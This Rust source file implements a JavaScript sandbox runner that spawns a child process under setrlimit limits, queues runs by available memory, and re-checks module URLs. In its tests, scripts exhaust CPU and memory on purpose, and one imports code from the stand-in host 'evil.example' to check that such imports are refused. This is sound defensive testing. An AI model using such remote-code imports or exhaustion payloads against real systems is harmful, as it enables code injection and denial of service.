// SPDX-FileCopyrightText: 2026 Perter Technology Solutions Private Limited
// SPDX-License-Identifier: Apache-2.0

use std::{
    path::{Path, PathBuf},
    process::{ExitStatus, Stdio},
    sync::OnceLock,
    time::{Duration, Instant},
};

use js_sandbox::{
    CHILD_FLAG, LOCKDOWN_FAILED,
    protocol::{ChildMessage, ChildOutcome, ParentMessage, RunLimits, RunReport, RunRequest},
    resolve::{MAIN_MODULE, check_url},
};
use tokio::{
    io::{AsyncBufRead, AsyncBufReadExt, AsyncReadExt, AsyncWriteExt, BufReader},
    process::{ChildStdin, Command},
    sync::Semaphore,
};

use crate::services::{npm_cdn, system_metrics::memory_limit_bytes};

pub const WALL_LIMIT: Duration = Duration::from_secs(60);
const ADDRESS_SPACE_BYTES: u64 = 1024 * 1024 * 1024;
const CPU_SECONDS: u64 = 35;
const OPEN_FILES: u64 = 16;
const MAX_MODULES: usize = 200;
// Failed downloads are counted too, or a loop of caught imports could send requests for a minute.
const MAX_FAILED_MODULES: usize = 10;
const MAX_MODULE_BYTES: usize = 40 * 1024 * 1024;
const MAX_MESSAGE_BYTES: usize = 64 * 1024 * 1024;
const MAX_CONCURRENT_RUNS: u64 = 4;
// One run at its limits, with the copies of its files on both sides of the pipe.
const MEMORY_PER_RUN: u64 = 512 * 1024 * 1024;
const QUEUE_LIMIT: Duration = Duration::from_secs(30);
const STDERR_BYTES: u64 = 16 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RunOutcome {
    Ok,
    ScriptError,
    TimedOut,
    OutOfMemory,
    LimitExceeded,
    PackageRefused,
    Crashed,
    Unavailable,
}

impl From<ChildOutcome> for RunOutcome {
    fn from(outcome: ChildOutcome) -> Self {
        match outcome {
            ChildOutcome::Ok => Self::Ok,
            ChildOutcome::ScriptError => Self::ScriptError,
            ChildOutcome::TimedOut => Self::TimedOut,
            ChildOutcome::OutOfMemory => Self::OutOfMemory,
            ChildOutcome::LimitExceeded => Self::LimitExceeded,
            ChildOutcome::PackageRefused => Self::PackageRefused,
        }
    }
}

pub struct LoadedModule {
    pub url: String,
    pub sha256: String,
    pub bytes: usize,
    pub cached: bool,
}

pub struct SandboxRun {
    pub outcome: RunOutcome,
    pub report: Option<RunReport>,
    pub modules: Vec<LoadedModule>,
    pub failure: Option<String>,
    pub wall_ms: u64,
    /// The limit a timed-out run hit.
    pub timeout_s: Option<u64>,
    pub limits: RunLimits,
}

enum Failure {
    Unavailable(String),
    Crashed(String),
    OutOfMemory(String),
    CpuLimit,
}

fn permits() -> &'static Semaphore {
    static PERMITS: OnceLock<Semaphore> = OnceLock::new();
    PERMITS.get_or_init(|| Semaphore::new(concurrent_runs(memory_limit_bytes())))
}

fn concurrent_runs(memory: Option<u64>) -> usize {
    let runs = memory.map_or(MAX_CONCURRENT_RUNS, |bytes| bytes / MEMORY_PER_RUN);
    usize::try_from(runs.clamp(1, MAX_CONCURRENT_RUNS)).unwrap_or(1)
}

/// Runs `code` in a fresh `--js-sandbox` child of this binary.
pub async fn run(code: &str, cache_dir: &Path) -> SandboxRun {
    match std::env::current_exe() {
        Ok(exe) => run_with(&exe, code, cache_dir).await,
        Err(e) => finished(
            Instant::now(),
            Vec::new(),
            Err(Failure::Unavailable(format!(
                "sandbox binary not found: {e}"
            ))),
        ),
    }
}

pub async fn run_with(exe: &Path, code: &str, cache_dir: &Path) -> SandboxRun {
    let queued = Instant::now();
    let Ok(Ok(_permit)) = tokio::time::timeout(QUEUE_LIMIT, permits().acquire()).await else {
        return finished(
            queued,
            Vec::new(),
            Err(Failure::Unavailable(
                "too many code runs are in progress; try again in a moment".into(),
            )),
        );
    };
    let started = Instant::now();
    let mut modules = Vec::new();
    let driven = tokio::time::timeout(
        WALL_LIMIT,
        drive(exe.to_path_buf(), code, cache_dir, &mut modules),
    )
    .await;
    match driven {
        Ok(result) => finished(started, modules, result),
        Err(_) => SandboxRun {
            outcome: RunOutcome::TimedOut,
            timeout_s: Some(WALL_LIMIT.as_secs()),
            failure: Some(format!(
                "the run took longer than {} seconds and was stopped",
                WALL_LIMIT.as_secs()
            )),
            ..finished(started, modules, Err(Failure::CpuLimit))
        },
    }
}

fn finished(
    started: Instant,
    modules: Vec<LoadedModule>,
    result: Result<RunReport, Failure>,
) -> SandboxRun {
    let limits = RunLimits::default();
    let (outcome, report, failure): (RunOutcome, _, _) = match result {
        Ok(report) => (report.outcome.into(), Some(report), None),
        Err(Failure::Unavailable(message)) => (RunOutcome::Unavailable, None, Some(message)),
        Err(Failure::Crashed(message)) => (RunOutcome::Crashed, None, Some(message)),
        Err(Failure::OutOfMemory(message)) => (RunOutcome::OutOfMemory, None, Some(message)),
        Err(Failure::CpuLimit) => (
            RunOutcome::TimedOut,
            None,
            Some(format!(
                "the run used more than {CPU_SECONDS} seconds of CPU"
            )),
        ),
    };
    let timeout_s = (outcome == RunOutcome::TimedOut).then(|| match report {
        Some(_) => limits.cpu_ms / 1000,
        None => CPU_SECONDS,
    });
    SandboxRun {
        outcome,
        timeout_s,
        report,
        modules,
        failure,
        wall_ms: u64::try_from(started.elapsed().as_millis()).unwrap_or(u64::MAX),
        limits,
    }
}

async fn drive(
    exe: PathBuf,
    code: &str,
    cache_dir: &Path,
    modules: &mut Vec<LoadedModule>,
) -> Result<RunReport, Failure> {
    let mut command = Command::new(exe);
    command
        .arg(CHILD_FLAG)
        .env_clear()
        .current_dir("/")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true);
    // SAFETY: only async-signal-safe setrlimit calls run between fork and exec.
    unsafe {
        command.pre_exec(apply_limits);
    }
    let mut child = command
        .spawn()
        .map_err(|e| Failure::Unavailable(format!("sandbox did not start: {e}")))?;
    let (Some(mut stdin), Some(stdout), Some(stderr)) =
        (child.stdin.take(), child.stdout.take(), child.stderr.take())
    else {
        return Err(Failure::Unavailable("sandbox pipes unavailable".into()));
    };
    let stderr_task = tokio::spawn(async move {
        let mut text = String::new();
        let _ = stderr.take(STDERR_BYTES).read_to_string(&mut text).await;
        text
    });
    let mut stdout = BufReader::new(stdout);
    let request_limits = RunLimits::default();
    let request = ParentMessage::Run(RunRequest {
        code: code.to_owned(),
        limits: request_limits,
    });
    let mut module_bytes = 0usize;
    let mut failed_modules = 0usize;
    if send(&mut stdin, &request).await.is_ok() {
        while let Some(line) = read_line_capped(&mut stdout, MAX_MESSAGE_BYTES).await {
            match serde_json::from_slice::<ChildMessage>(&line) {
                Ok(ChildMessage::Load { url, importer }) => {
                    let loaded = if failed_modules < MAX_FAILED_MODULES {
                        load(&url, &importer, cache_dir, modules, &mut module_bytes).await
                    } else {
                        Err(format!(
                            "{MAX_FAILED_MODULES} packages already failed to load"
                        ))
                    };
                    let reply = match loaded {
                        Ok(source) => ParentMessage::Module { url, source },
                        Err(message) => {
                            failed_modules += 1;
                            ParentMessage::LoadError { url, message }
                        }
                    };
                    if send(&mut stdin, &reply).await.is_err() {
                        break;
                    }
                }
                Ok(ChildMessage::Done(report)) => {
                    let _ = child.wait().await;
                    // The engine applied these limits; checking again keeps them if it is subverted.
                    return if report.is_within(&request_limits) {
                        Ok(report)
                    } else {
                        Err(Failure::Crashed("the sandbox broke its own limits".into()))
                    };
                }
                Err(_) => break,
            }
        }
    }
    let _ = child.start_kill();
    let status = child.wait().await.ok();
    let stderr = stderr_task.await.unwrap_or_default();
    Err(classify_exit(status, &stderr))
}

async fn load(
    url: &str,
    importer: &str,
    cache_dir: &Path,
    modules: &mut Vec<LoadedModule>,
    module_bytes: &mut usize,
) -> Result<String, String> {
    // The child already checked this; checking again keeps the policy even if the engine is subverted.
    check_url(url, importer)?;
    if importer != MAIN_MODULE && !modules.iter().any(|module| module.url == importer) {
        return Err(format!("{importer} was never loaded"));
    }
    if modules.len() >= MAX_MODULES {
        return Err(format!("a run may load at most {MAX_MODULES} modules"));
    }
    let fetched = npm_cdn::fetch(url, cache_dir).await?;
    *module_bytes += fetched.bytes;
    if *module_bytes > MAX_MODULE_BYTES {
        return Err(format!(
            "a run may load at most {} MiB of modules",
            MAX_MODULE_BYTES / (1024 * 1024)
        ));
    }
    modules.push(LoadedModule {
        url: url.to_owned(),
        sha256: fetched.sha256,
        bytes: fetched.bytes,
        cached: fetched.cached,
    });
    Ok(fetched.source)
}

async fn send(stdin: &mut ChildStdin, message: &ParentMessage) -> std::io::Result<()> {
    let mut line = serde_json::to_vec(message).map_err(std::io::Error::other)?;
    line.push(b'\n');
    stdin.write_all(&line).await?;
    stdin.flush().await
}

/// One newline-terminated message, or None at end of stream or when it exceeds `max`.
async fn read_line_capped<R: AsyncBufRead + Unpin>(reader: &mut R, max: usize) -> Option<Vec<u8>> {
    let mut line = Vec::new();
    loop {
        let buffer = reader.fill_buf().await.ok()?;
        if buffer.is_empty() {
            return None;
        }
        let (chunk, done) = match buffer.iter().position(|&b| b == b'\n') {
            Some(i) => (&buffer[..i], Some(i + 1)),
            None => (buffer, None),
        };
        if line.len() + chunk.len() > max {
            return None;
        }
        line.extend_from_slice(chunk);
        let used = done.unwrap_or(buffer.len());
        reader.consume(used);
        if done.is_some() {
            return Some(line);
        }
    }
}

fn classify_exit(status: Option<ExitStatus>, stderr: &str) -> Failure {
    use std::os::unix::process::ExitStatusExt;
    if status.and_then(|s| s.signal()) == Some(libc::SIGXCPU) {
        return Failure::CpuLimit;
    }
    if status.and_then(|s| s.code()) == Some(LOCKDOWN_FAILED) {
        eprintln!("code sandbox refused to start: {}", stderr.trim());
        return Failure::Unavailable("code can't be isolated on this server".into());
    }
    if stderr.contains("memory allocation of") || stderr.contains("out of memory") {
        return Failure::OutOfMemory("the run ran out of memory".into());
    }
    let how = match status {
        Some(status) => match status.signal() {
            Some(signal) => format!("was killed by signal {signal}"),
            None => format!("exited with {status}"),
        },
        None => "ended unexpectedly".into(),
    };
    Failure::Crashed(format!("the sandbox {how} before reporting"))
}

fn apply_limits() -> std::io::Result<()> {
    prefer_child_for_oom_kill();
    for (resource, value) in [
        (libc::RLIMIT_AS, ADDRESS_SPACE_BYTES),
        (libc::RLIMIT_CPU, CPU_SECONDS),
        (libc::RLIMIT_FSIZE, 0),
        (libc::RLIMIT_NOFILE, OPEN_FILES),
        (libc::RLIMIT_CORE, 0),
    ] {
        // At the hard CPU limit the kernel sends SIGKILL; the soft one's SIGXCPU says why it ended.
        let limit = libc::rlimit {
            rlim_cur: value,
            rlim_max: value + libc::rlim_t::from(resource == libc::RLIMIT_CPU),
        };
        // SAFETY: setrlimit only reads the struct passed by reference.
        if unsafe { libc::setrlimit(resource, &limit) } != 0 {
            return Err(std::io::Error::last_os_error());
        }
    }
    Ok(())
}

// The child shares the API container's memory cap; when that cap is hit, the kernel must kill
// the run, not the API. Best effort: a refused write leaves the default score.
fn prefer_child_for_oom_kill() {
    // SAFETY: open, write and close are async-signal-safe and touch only this process's own file.
    unsafe {
        let fd = libc::open(
            c"/proc/self/oom_score_adj".as_ptr(),
            libc::O_WRONLY | libc::O_CLOEXEC,
        );
        if fd >= 0 {
            libc::write(fd, b"1000".as_ptr().cast(), 4);
            libc::close(fd);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[tokio::test]
    async fn lines_over_the_cap_end_the_stream() {
        let mut reader = BufReader::new(&b"{\"a\":1}\nxxxxxxxxxxxxxxxx\n"[..]);
        assert_eq!(
            read_line_capped(&mut reader, 8).await.unwrap(),
            b"{\"a\":1}"
        );
        assert!(read_line_capped(&mut reader, 8).await.is_none());
        let mut partial = BufReader::new(&b"no newline"[..]);
        assert!(read_line_capped(&mut partial, 64).await.is_none());
    }

    #[test]
    fn exits_are_classified() {
        use std::os::unix::process::ExitStatusExt;
        assert!(matches!(
            classify_exit(Some(ExitStatus::from_raw(libc::SIGXCPU)), ""),
            Failure::CpuLimit
        ));
        assert!(matches!(
            classify_exit(
                Some(ExitStatus::from_raw(libc::SIGABRT)),
                "memory allocation of 8 bytes failed"
            ),
            Failure::OutOfMemory(_)
        ));
        assert!(matches!(
            classify_exit(Some(ExitStatus::from_raw(libc::SIGSEGV)), ""),
            Failure::Crashed(_)
        ));
        assert!(matches!(
            classify_exit(Some(ExitStatus::from_raw(LOCKDOWN_FAILED << 8)), ""),
            Failure::Unavailable(_)
        ));
    }

    #[test]
    fn small_servers_run_fewer_scripts_at_once() {
        const MIB: u64 = 1024 * 1024;
        assert_eq!(concurrent_runs(Some(256 * MIB)), 1);
        assert_eq!(concurrent_runs(Some(512 * MIB)), 1);
        assert_eq!(concurrent_runs(Some(1024 * MIB)), 2);
        assert_eq!(concurrent_runs(Some(u64::MAX)), 4);
        assert_eq!(concurrent_runs(None), 4);
    }

    // Spawns the real API binary; the VM test script sets GRENGIN_TEST_API_EXE.
    fn api_exe() -> Option<PathBuf> {
        std::env::var_os("GRENGIN_TEST_API_EXE").map(PathBuf::from)
    }

    #[tokio::test]
    #[ignore]
    async fn the_child_process_runs_code_and_reports_limits() {
        let exe = api_exe().expect("GRENGIN_TEST_API_EXE");
        let cache = std::env::temp_dir().join("js-cache-runner-test");
        let ok = run_with(
            &exe,
            "grengin.writeFile('a.txt', 'hi'); export default 1 + 1;",
            &cache,
        )
        .await;
        assert_eq!(ok.outcome, RunOutcome::Ok, "{:?}", ok.failure);
        let report = ok.report.unwrap();
        assert_eq!(report.result, Some(serde_json::json!(2)));
        assert_eq!(report.files.len(), 1);

        let busy = run_with(&exe, "while (true) {}", &cache).await;
        assert_eq!(busy.outcome, RunOutcome::TimedOut);
        assert_eq!(busy.timeout_s, Some(30));

        let hog = run_with(
            &exe,
            "const a = []; while (true) a.push(new Uint8Array(1 << 24));",
            &cache,
        )
        .await;
        assert_eq!(hog.outcome, RunOutcome::OutOfMemory, "{:?}", hog.failure);

        let refused = run_with(
            &exe,
            "import x from 'https://evil.example/x@1.0.0/x.js';",
            &cache,
        )
        .await;
        assert_eq!(refused.outcome, RunOutcome::PackageRefused);
        assert!(refused.modules.is_empty());
    }

    #[tokio::test]
    #[ignore]
    async fn concurrent_runs_queue_behind_the_permit_limit() {
        let exe = api_exe().expect("GRENGIN_TEST_API_EXE");
        let cache = std::env::temp_dir().join("js-cache-runner-test");
        let started = Instant::now();
        let runs = (0..20).map(|i| {
            let exe = exe.clone();
            let cache = cache.clone();
            async move { run_with(&exe, &format!("export default {i};"), &cache).await }
        });
        let results = futures_util::future::join_all(runs).await;
        assert!(results.iter().all(|r| r.outcome == RunOutcome::Ok));
        println!("20 runs in {} ms", started.elapsed().as_millis());
    }
}
